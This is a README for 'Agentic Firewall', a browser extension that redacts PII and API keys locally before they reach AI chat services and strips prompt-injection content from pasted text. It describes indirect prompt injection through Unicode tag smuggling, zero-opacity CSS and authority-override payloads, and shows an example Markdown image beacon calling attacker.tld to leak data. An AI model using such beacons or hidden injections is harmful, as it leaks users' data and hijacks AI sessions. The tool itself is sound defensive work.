# 🛡️ Agentic Firewall (`v1.1.0`)

**Local-Only AI PII Vault, Live Response Re-Hydration & Indirect Prompt Injection Shield for Web LLMs**

![Manifest V3](https://img.shields.io/badge/Manifest-V3-10B981?style=flat-square)
![Zero Servers](https://img.shields.io/badge/Backend_Servers-0_(100%25_Local)-0F172A?style=flat-square)
![License: MIT](https://img.shields.io/badge/License-MIT-34D399?style=flat-square)
![Browsers](https://img.shields.io/badge/Browsers-Chrome_%7C_Brave_%7C_Edge_%7C_Arc_%7C_Firefox-blue?style=flat-square)

> **"uBlock Origin for the Agentic Web."**  
> Automatically redact SSNs, live API keys, payment cards, emails, and phone numbers **locally inside your browser** before text ever reaches ChatGPT, Claude, Gemini, Perplexity, Copilot, Grok, or DeepSeek—then seamlessly **re-hydrate** the real values on your screen when the AI replies.

![Agentic Firewall Before & After](docs/cws-screenshot-1280x800.png)

---

## 🚨 Why This Exists

Every day, developers, mortgage & financial professionals, attorneys, operators, and founders paste raw emails, customer notes, `.env` configs, and web snippets into cloud AI chat boxes. Doing so creates two immediate security exposures:

1. **Irreversible Secret & PII Leakage:** Live API keys (`sk-proj-...`, `AIza...`, `ghp_...`, `AKIA...`), JWTs, PEM private keys, Social Security numbers, credit cards, and client contact records enter third-party cloud logs and context windows.
2. **Indirect Prompt Injection (IPI) & ASCII Smuggling:** Text copied from untrusted webpages or documents can carry zero-width Unicode tag characters (`U+E0000`–`U+E007F`, `U+200B`–`U+200F`), zero-opacity CSS directives, authority-override payloads, and external Markdown tracking beacons (`![img](https://attacker.tld/leak?q=...)`) engineered to hijack AI sessions.

**Agentic Firewall** intercepts pastes and prompt submissions strictly client-side—making **zero external network calls**.

---

## ✨ Core Capabilities (`v1.1.0`)

* **🔒 Deterministic Local PII & Secret Tokenization:**
  * **Secrets & Credentials:** OpenAI, Anthropic, Google AI (`AIza...`), GitHub PATs (`ghp_...`), AWS Access Keys (`AKIA...`), Slack tokens, Stripe live keys, JWTs, and PEM private keys → `[REDACTED_SECRET_1]`, `[REDACTED_JWT_1]`
  * **Financial Identifiers:** US Social Security Numbers and **Luhn-checksum-verified** payment cards (eliminating false positives on arbitrary 16-digit IDs) → `[REDACTED_SSN_1]`, `[REDACTED_CARD_1]`
  * **Client Contact Info:** Email addresses and phone numbers → `[REDACTED_EMAIL_1]`, `[REDACTED_PHONE_1]`
* **⚡ Live Local Response Re-Hydration:**
  * Ephemeral token mappings live strictly in volatile browser session memory (`chrome.storage.session`)—never written to disk or external servers.
  * When the cloud LLM replies using `[REDACTED_EMAIL_1]`, Agentic Firewall automatically restores the real email locally in your DOM view (plus a 1-click **Re-hydrate** pill and **Purge Session Vault** button).
* **🧹 Prompt Injection & Unicode Smuggling Neutralizer:**
  * Strips invisible zero-width, bidirectional override, and Unicode tag smuggling characters on paste.
  * Neutralizes high-signal prompt-override directives and blocks external Markdown image exfiltration beacons (`[BLOCKED_EXTERNAL_IMAGE_BEACON]`).
* **🔎 1-Click Active Webpage Trap Scanner:**
  * Click **"Scan Active Tab for Hidden AI Traps"** in the toolbar popup to audit any webpage DOM for `opacity: 0`, `font-size: 0`, off-screen CSS, or `aria-hidden` prompt-injection payloads before feeding that page to an AI assistant.
* **🧪 Built-In Offline Verification Lab:**
  * Open `sandbox/test-lab.html` (via **Interactive Test Lab** in the popup) to test PII tokenization, simulated AI response re-hydration, and hidden CSS trap detection completely offline.

---

## 🌐 Cross-Browser Compatibility

Agentic Firewall is built on standard WebExtensions **Manifest V3** using vanilla ES6 JavaScript with zero external dependencies:

| Browser | Compatibility | Installation Method |
| :--- | :--- | :--- |
| **Google Chrome** | Full native support | Chrome Web Store or `chrome://extensions` → **Load unpacked** |
| **Brave / Arc / Vivaldi / Opera** | Full native support (Chromium MV3) | Chrome Web Store or `brave://extensions` → **Load unpacked** |
| **Microsoft Edge** | Full native support (Chromium MV3) | Chrome Web Store or `edge://extensions` → **Load unpacked** |
| **Mozilla Firefox (121+)** | Supported (`manifest.firefox.json` included) | Copy `manifest.firefox.json` over `manifest.json`, then `about:debugging` → **Load Temporary Add-on** |
| **Apple Safari (16.4+)** | Convertible via Xcode wrapper | `xcrun safari-web-extension-converter .` |

---

## 🚀 Quick Install & Zero-Trust Security Audit (60 Seconds)

We encourage every security-conscious user and IT administrator to verify our zero-network guarantee firsthand—and loading unpacked from a clean audited Git tag eliminates auto-update supply-chain risk:

```bash
git clone https://github.com/rossrostami/Agentic-Firewall-Browser-Extension-.git
cd Agentic-Firewall-Browser-Extension-
```

1. Open Chrome/Brave/Edge and navigate to `chrome://extensions`.
2. Toggle **Developer mode** ON (top right).
3. Click **Load unpacked** and select the cloned `Agentic-Firewall-Browser-Extension-` folder.
4. Click the **Agentic Firewall** shield icon in your toolbar → click **Interactive Test Lab**.
5. *(Optional Audit)*: On `chrome://extensions`, click **Inspect views: service worker** → open the **Network** tab. Paste sample secrets and run scans—confirm **0 outbound network requests**.

---

## 🏢 Enterprise IT Deployment (Google Workspace & Microsoft Intune)

Regulated teams (lending, legal, healthcare, accounting, engineering) can deploy Agentic Firewall across all managed Chromium browsers without routing company prompts through a third-party DLP proxy cloud. Once published on the Chrome Web Store, push the Extension ID via:
* **Google Workspace Admin Console:** `Devices > Chrome > Apps & extensions > Users & browsers` → Force install.
* **Microsoft Intune / GPO:** Configure `ExtensionInstallForcelist` with `<EXTENSION_ID>;https://clients2.google.com/service/update2/crx`.

---

## 📁 Repository Structure

```text
├── manifest.json            # Zero-warning Chromium Manifest V3 config (Chrome, Brave, Edge, Arc, Opera)
├── manifest.firefox.json    # Firefox Gecko Manifest V3 config
├── background.js            # Local badge counter & session vault access worker
├── src/
│   ├── firewall-core.js     # Deterministic Luhn, PII vault, Unicode & IPI DOM engine
│   ├── content.js           # AI chat paste/submit shield & MutationObserver re-hydrator
│   └── content.css          # Non-intrusive floating status pill & audit toast styles
├── popup/
│   ├── popup.html           # Toolbar control center UI
│   ├── popup.css            # Dark-mode styling
│   └── popup.js             # Layer toggles, Active Tab DOM X-Ray trigger & vault purge
├── sandbox/
│   ├── test-lab.html        # Offline interactive verification playground
│   └── test-lab.js          # Sample attack + PII tokenization & re-hydration simulator
├── icons/                   # 16px, 32px, 48px, 128px shield icons
└── PRIVACY_POLICY.html      # Zero-data-collection privacy policy
```

---

## 📜 License

Released under the **MIT License**. Built for human and AI sovereignty.
